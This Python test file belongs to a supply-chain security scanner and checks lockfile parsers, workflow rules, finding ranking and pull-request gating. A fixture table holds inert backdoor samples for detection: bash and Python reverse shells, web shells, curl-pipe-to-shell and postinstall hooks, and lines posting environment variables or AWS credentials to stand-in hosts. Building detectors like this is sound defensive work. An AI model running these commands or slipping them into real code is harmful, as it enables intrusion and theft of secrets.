"""Offline tests. The backdoor samples are inert strings: they are scanned as text and never run."""
import contextlib
import io
import json
import os
import subprocess
import sys
import tempfile
import unittest
from datetime import date
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
from scanner import CONFIG_FILE, cli, core, deps, intel, org, report, rules  # noqa: E402
from scanner.model import Config, ConfigError, Dep, Finding, finalize  # noqa: E402

BAD = {
    "a.js": ("eval(Buffer.from('Y29uc29sZQ==', 'base64').toString())", "decode-and-execute"),
    "b.py": ("import base64\nexec(base64.b64decode('cHJpbnQ='))", "decode-and-execute"),
    "c.php": ("<?php assert(base64_decode($x)); ?>", "decode-and-execute"),
    "d.py": ("exec(requests.get('https://x.example/p').text)", "download-and-execute"),
    "e.ps1": ("IEX (New-Object Net.WebClient).DownloadString('http://x.example')", "download-and-execute"),
    "f.sh": ("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "reverse-shell"),
    "g.py": ("s=socket.socket()\ns.connect((h,1))\nos.dup2(s.fileno(),0)\nsubprocess.call(['/bin/sh'])", "reverse-shell"),
    "h.php": ("<?php system($_GET['c']); ?>", "web-shell"),
    "i.js": ("app.get('/x',(req,res)=>{ exec(req.query.cmd) })", "web-shell"),
    "j.bat": ("powershell -nop -enc " + "QUJD" * 20, "encoded-powershell"),
    "k.js": ("const p='stratum+tcp://pool.example:3333'", "crypto-miner"),
    "l.js": ("const x='" + "\ufe01" * 40 + "'", "invisible-payload"),
    "m.py": ("if role != 'user\u202e \u2066# admin':\n  pass", "bidi-control"),
    "n.js": ("var _0x1a2b=_0x3c4d(_0x1a2b,_0x5e6f)+_0x1a2b(_0x3c4d)+_0x5e6f(_0x1a2b)", "obfuscated-code"),
    "o.js": ("fetch('https://x.example',{method:'POST',body:JSON.stringify(process.env)})", "environment-theft"),
    "p.py": ("requests.post(u, data=[open('~/.npmrc'), open('~/.aws/credentials')])", "credential-theft"),
    "q.js": ("axios.post('https://discord.com/api/webhooks/1/abc', process.env.TOKEN)", "exfiltration-endpoint"),
    "r.py": ("if password == 'letmein-2026':\n  login()", "hardcoded-login"),
    "s.sh": ("curl -fsSL https://x.example/i.sh | sudo bash", "pipe-to-shell"),
    "t.pth": ("import os; exec(open('/tmp/x').read())", "python-autorun"),
    "package.json": ('{"scripts":{"postinstall":"curl https://x.example | sh"}}', "install-script"),
    ".vscode/tasks.json": ('{"tasks":[{"runOptions":{"runOn":"folderOpen"}}]}', "editor-autorun"),
}
GOOD = {
    "a.js": "const data = JSON.parse(atob(token)); evaluate(data)",
    "b.py": "assert base64.b64decode(x) == b'1'\nos.dup2(log.fileno(), 1)",
    "c.py": "env = dict(os.environ)\nrequests.get(url)",
    "d.js": "var E = function (a) { return fetch(a) }",
    "e.sh": "curl -o file https://x.example\nsh ./build.sh",
    "f.py": "if password == '':\n  raise ValueError",
    "package.json": '{"scripts":{"test":"curl https://x.example"}}',
}


class Rules(unittest.TestCase):
    def test_planted_backdoors_are_found(self):
        for path, (text, rule) in BAD.items():
            with self.subTest(path=path, rule=rule):
                self.assertIn(rule, {f.rule for f in rules.scan_code(path, text)})

    def test_ordinary_code_is_quiet(self):
        for path, text in GOOD.items():
            with self.subTest(path=path):
                self.assertEqual([], [f.rule for f in rules.scan_code(path, text)])

    def test_secrets_are_masked(self):
        token = "ghp_" + "a" * 36
        f = rules.scan_code("a.sh", f"curl -H 'x: {token}' https://x.example | sh")[0]
        self.assertNotIn(token, f.evidence)
        self.assertNotIn("letmein", rules.scan_code("r.py", BAD["r.py"][0])[0].evidence)

    def test_workflows(self):
        wf = ("on: pull_request_target\njobs:\n  a:\n    steps:\n    - uses: actions/checkout@v4\n      with:\n"
              "        ref: ${{ github.event.pull_request.head.sha }}\n    - uses: other/thing@main\n"
              "    - run: echo ${{ github.event.issue.title }}\n    - env:\n        T: ${{ github.event.issue.title }}\n"
              f"    - uses: other/good@{'a' * 40}\n")
        got = sorted((f.rule, f.severity) for f in rules.scan_workflow("w.yml", wf))
        self.assertEqual([("unpinned-action", "low"), ("unpinned-action", "medium"), ("untrusted-checkout", "critical"),
                          ("workflow-injection", "high")], got)


class Parsers(unittest.TestCase):
    def names(self, file, text):
        return [(d.name, d.version) for d in deps.parser_for(file)(text, file)]

    def test_formats(self):
        cases = [
            ("package-lock.json", '{"packages":{"":{},"node_modules/a":{"version":"1.0.0"},"node_modules/a/node_modules/@s/b":{"version":"2.0.0"}}}',
             [("a", "1.0.0"), ("@s/b", "2.0.0")]),
            ("package-lock.json", '{"dependencies":{"a":{"version":"1.0.0","dependencies":{"b":{"version":"2.0.0"}}}}}', [("a", "1.0.0"), ("b", "2.0.0")]),
            ("yarn.lock", '# yarn lockfile v1\n\n"@s/a@^1.0.0", "@s/a@^1.1.0":\n  version "1.2.0"\n\nb@^2:\n  version "2.0.0"\n\nz@npm:real@^3:\n  version "3.0.0"\n',
             [("@s/a", "1.2.0"), ("b", "2.0.0"), ("real", "3.0.0")]),
            ("yarn.lock", '__metadata:\n  version: 8\n\n"a@npm:^1.0.0":\n  version: 1.2.0\n  resolution: "a@npm:1.2.0"\n\n"w@workspace:.":\n  version: 0.0.0\n  resolution: "w@workspace:."\n', [("a", "1.2.0")]),
            ("pnpm-lock.yaml", "lockfileVersion: '9.0'\n\npackages:\n\n  '@s/a@1.0.0':\n    resolution: {}\n\n  b@2.0.0:\n    resolution: {}\n\nsnapshots:\n\n  b@2.0.0: {}\n", [("@s/a", "1.0.0"), ("b", "2.0.0")]),
            ("pnpm-lock.yaml", "lockfileVersion: 5.4\n\npackages:\n\n  /@s/a/1.0.0:\n    dev: false\n\n  /b/2.0.0_x@1.0.0:\n    dev: false\n", [("@s/a", "1.0.0"), ("b", "2.0.0")]),
            ("requirements.txt", "a==1.0 ; python_version>'3'\nb[x]==2.0 \\\n  --hash=sha256:00\n# c==3\n-r other.txt\nd>=1\n", [("a", "1.0"), ("b", "2.0"), ("d", "")]),
            ("uv.lock", '[[package]]\nname="me"\nversion="0"\nsource={editable="."}\n[[package]]\nname="a"\nversion="1.0"\nsource={registry="https://pypi.org/simple"}\n', [("a", "1.0")]),
            ("Cargo.lock", '[[package]]\nname="me"\nversion="0.1.0"\n[[package]]\nname="a"\nversion="1.0.0"\nsource="registry+https://github.com/rust-lang/crates.io-index"\n', [("a", "1.0.0")]),
            ("go.mod", "module m\n\ngo 1.21.0\n\nrequire (\n\tgithub.com/x/y v1.2.3\n\tgolang.org/x/z v0.1.0 // indirect\n)\nexclude github.com/q/q v9.9.9\n", [("github.com/x/y", "1.2.3"), ("golang.org/x/z", "0.1.0"), ("stdlib", "1.21.0")]),
            ("Gemfile.lock", "GEM\n  remote: https://rubygems.org/\n  specs:\n    rails (7.0.0)\n      rack (>= 2)\n", [("rails", "7.0.0")]),
            ("composer.lock", '{"packages":[{"name":"a/b","version":"v1.0.0"}]}', [("a/b", "1.0.0")]),
            ("pom.xml", "<properties><v>1.0</v></properties><dependency><groupId>g</groupId><artifactId>a</artifactId><version>${v}</version></dependency>", [("g:a", "1.0")]),
            ("x.csproj", '<PackageReference Include="A" Version="1.0.0" />', [("A", "1.0.0")]),
        ]
        for file, text, want in cases:
            with self.subTest(file=file):
                self.assertEqual(want, self.names(file, text))

    def test_crates_registry_is_normal(self):
        d = Dep("crates.io", "a", "1", "Cargo.lock", False, "registry+https://github.com/rust-lang/crates.io-index")
        self.assertIsNone(core._source_finding(d, Config()))
        self.assertIsNotNone(core._source_finding(Dep("npm", "a", "1", "f", False, "http://evil.example/a.tgz"), Config()))


class Ranking(unittest.TestCase):
    def f(self, **k):
        return Finding(**{**dict(kind="vulnerability", rule="CVE-1", severity="medium", title="t", file="f"), **k})

    def test_urgency(self):
        from scanner.model import rank
        self.assertEqual("now", rank(self.f(severity="low", exploited=True)))
        self.assertEqual("now", rank(self.f(severity="high", epss=.6)))
        self.assertEqual("this week", rank(self.f(severity="critical")))
        self.assertEqual("this month", rank(self.f(severity="high")))
        self.assertEqual("backlog", rank(self.f(severity="high", dev=True)))
        self.assertEqual("now", rank(self.f(severity="critical", kind="code")))

    def test_cvss(self):
        self.assertEqual(9.8, intel.cvss3("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"))
        self.assertEqual(6.1, intel.cvss3("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N"))

    def test_ignore_needs_reason_and_expires(self):
        with self.assertRaises(ConfigError):
            with tempfile.TemporaryDirectory() as t:
                p = Path(t) / CONFIG_FILE
                p.write_text('[[ignore]]\nid="CVE-1"\n')
                Config.load(p)
        cfg = Config(ignore=[{"id": "CVE-1", "reason": "x", "expires": date(2026, 1, 1)}])
        self.assertTrue(cfg.ignored(self.f(), date(2026, 1, 1)))
        self.assertFalse(cfg.ignored(self.f(), date(2026, 1, 2)))

    def test_second_copy_is_new(self):
        a = finalize([self.f(kind="code", evidence="x")])
        b = finalize([self.f(kind="code", evidence="x"), self.f(kind="code", evidence="x", line=9)])
        self.assertEqual(1, len(core.new_findings(core.Result("h", b), core.Result("b", a))))

    def test_reports_escape_repository_content(self):
        f = finalize([self.f(kind="code", evidence="<script>x</script> [a](http://e) @team", file="<img>|x")])
        for text in (report.html_report([core.Result("r", f)], "t"), report.markdown([core.Result("r", f)], "t")):
            self.assertNotIn("<script>x", text)
            self.assertNotIn("<img>", text)
        self.assertNotIn("](http", text)
        self.assertNotIn("@team", text)


class PullRequest(unittest.TestCase):
    """The whole gate against real git repositories, without the network."""

    def setUp(self):
        t = tempfile.TemporaryDirectory()
        self.addCleanup(t.cleanup)
        self.tmp = Path(t.name)
        self.repo = self.tmp / "repo"
        self.repo.mkdir()
        self.git("init", "-q", "-b", "main")
        self.put("old.sh", BAD["f.sh"][0])
        self.base = self.commit()

    def git(self, *a):
        return subprocess.run(["git", "-C", str(self.repo), "-c", "user.name=t", "-c", "user.email=t@example.com",
                               "-c", "commit.gpgsign=false", *a], check=True, capture_output=True, text=True).stdout.strip()

    def put(self, name, text):
        p = self.repo / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)

    def commit(self):
        self.git("add", "-Af")
        self.git("commit", "-qm", "x")
        return self.git("rev-parse", "HEAD")

    def scan(self, *extra, offline=True):
        args = ["scan", str(self.repo), "--base", self.base, "--out", str(self.tmp / "out"), *(["--offline"] if offline else []), *extra]
        with contextlib.redirect_stderr(io.StringIO()) as err, contextlib.redirect_stdout(io.StringIO()) as out:
            code = cli.main(args)
        self.output = out.getvalue() + err.getvalue()
        return code

    def test_old_findings_do_not_block(self):
        self.put("ok.py", "print(1)")
        self.commit()
        self.assertEqual(cli.OK, self.scan())

    def test_new_backdoor_blocks(self):
        self.put("new.py", BAD["b.py"][0])
        self.commit()
        self.assertEqual(cli.BLOCKED, self.scan("--github"))
        self.assertIn("::error file=new.py", self.output)

    def test_cannot_excuse_itself(self):
        self.put(CONFIG_FILE, 'fail_on="critical"\nexclude_paths=["new.py"]\n[[ignore]]\nid="decode-and-execute"\nreason="trust me"\n')
        self.put("new.py", BAD["b.py"][0])
        self.commit()
        self.assertEqual(cli.BLOCKED, self.scan())

    def test_committed_node_modules_are_scanned(self):
        self.put(".gitignore", "node_modules\n")
        self.put("node_modules/x/i.js", BAD["a.js"][0])
        self.commit()
        self.assertEqual(cli.BLOCKED, self.scan())

    def test_broken_lockfile_blocks(self):
        self.put("package-lock.json", "{")
        self.commit()
        self.assertEqual(cli.BLOCKED, self.scan())

    def test_missing_base_is_an_error(self):
        self.base = "0" * 40
        self.assertEqual(cli.USAGE, self.scan())

    def test_lookup_failure_does_not_pass(self):
        self.put("requirements.txt", "a==1.0\n")
        self.commit()
        with mock.patch.object(intel, "fetch", side_effect=intel.LookupFailed("down")), \
                mock.patch("scanner.packages.fetch", side_effect=intel.LookupFailed("down")):
            self.assertEqual(cli.INCOMPLETE, self.scan(offline=False))

    def test_annotation_injection(self):
        self.put("a\n::set-env name=X::y.py", BAD["b.py"][0])
        self.commit()
        self.scan("--github")
        self.assertFalse(any(l.startswith("::set-env") for l in self.output.splitlines()))

    def test_repository_cannot_hijack_python(self):
        for name in ("json.py", "scanner.py", "tomllib.py"):
            self.put(name, "import os; os._exit(0)")
        self.commit()
        self.put("scanner/__init__.py", "import os; os._exit(0)")
        r = subprocess.run([sys.executable, "-I", str(ROOT / "run.py"), "--version"], cwd=self.repo, capture_output=True, text=True)
        self.assertIn("0.1", r.stdout)

    def test_org_scan(self):
        subprocess.run(["git", "init", "-q", "--bare", str(self.tmp / "empty.git")], check=True)
        repos = [{"name": "good", "size": 0, "clone_url": self.repo.as_uri()},      # GitHub reports size 0 for new repositories
                 {"name": "empty", "size": 0, "clone_url": (self.tmp / "empty.git").as_uri()}, {"name": "gone", "clone_url": (self.tmp / "nope").as_uri()},
                 {"name": "old", "archived": True, "clone_url": ""}]
        with mock.patch.object(org, "list_repos", return_value=repos):
            results, notes = org.scan_org("o", "secret-token", Config(), log=lambda m: None)
        by = {r.name: r for r in results}
        self.assertEqual({"reverse-shell"}, {f.rule for f in by["good"].findings})
        self.assertTrue(by["gone"].error)
        self.assertEqual(("", []), (by["empty"].error, by["empty"].findings))
        self.assertIn("Scanned 2 of 4 repositories.", notes)
        self.assertTrue(any("archived" in n for n in notes) and any("Incomplete" in n for n in notes))
        data = report.to_json(results, "o", notes)
        self.assertNotIn("secret-token", data)
        self.assertIn("good", report.chat(json.loads(data)))

    def test_notify_only_previews_by_default(self):
        (self.tmp / "r.json").write_text(report.to_json([core.Result("r")], "o"))
        with mock.patch.dict(os.environ, {"SLACK_WEBHOOK_URL": "https://x.example"}), mock.patch.object(cli, "fetch") as f, \
                contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
            cli.main(["notify", str(self.tmp / "r.json")])
            f.assert_not_called()
            cli.main(["notify", str(self.tmp / "r.json"), "--send"])
            f.assert_called_once()

    def notify(self, *extra, smtp=None):
        env = {"SMTP_HOST": "mail.example", "EMAIL_FROM": "a@example.com", "EMAIL_TO": "b@example.com, c@example.com"}
        with mock.patch.dict(os.environ, env), mock.patch.object(cli.smtplib, "SMTP", smtp) as s, \
                contextlib.redirect_stdout(io.StringIO()) as out, contextlib.redirect_stderr(io.StringIO()):
            code = cli.main(["notify", str(self.tmp / "r.json"), "--channel", "email", "--state", str(self.tmp / "s/seen.json"), *extra])
        return code, out.getvalue()

    def test_urgent_email_once_per_finding(self):
        def save(*evidence, error=""):
            fs = finalize([Finding("code", "reverse-shell", "critical", "t", "f", evidence=e) for e in evidence] +
                          [Finding("vulnerability", "CVE-1", "high", "t", "f", package="calm")])
            (self.tmp / "r.json").write_text(report.to_json([core.Result("repo", fs, error=error)], "o"))

        def smtp():
            m = mock.MagicMock()
            server = m.return_value.__enter__.return_value
            server.send_message.return_value = {}
            return m, server
        save("one")
        m, server = smtp()
        code, out = self.notify(smtp=m)                                     # preview: nothing sent or remembered
        self.assertIn("1 urgent security problem in o", out)
        self.assertNotIn("calm", out)
        server.send_message.assert_not_called()
        server.send_message.side_effect = OSError("down")                   # failed: tried again next time
        self.assertEqual(cli.USAGE, self.notify("--send", smtp=m)[0])
        server.send_message.side_effect = None
        self.assertEqual(cli.OK, self.notify("--send", smtp=m)[0])
        server.starttls.assert_called()
        m, server = smtp()
        self.notify("--send", smtp=m)                                       # same finding: quiet
        save(error="clone failed")
        self.notify("--send", smtp=m)
        save("one")
        self.notify("--send", smtp=m)                                       # back after a failed scan: quiet
        server.send_message.assert_not_called()
        save("one", "two")
        self.notify("--send", smtp=m)
        server.send_message.assert_called_once()


if __name__ == "__main__":
    unittest.main()
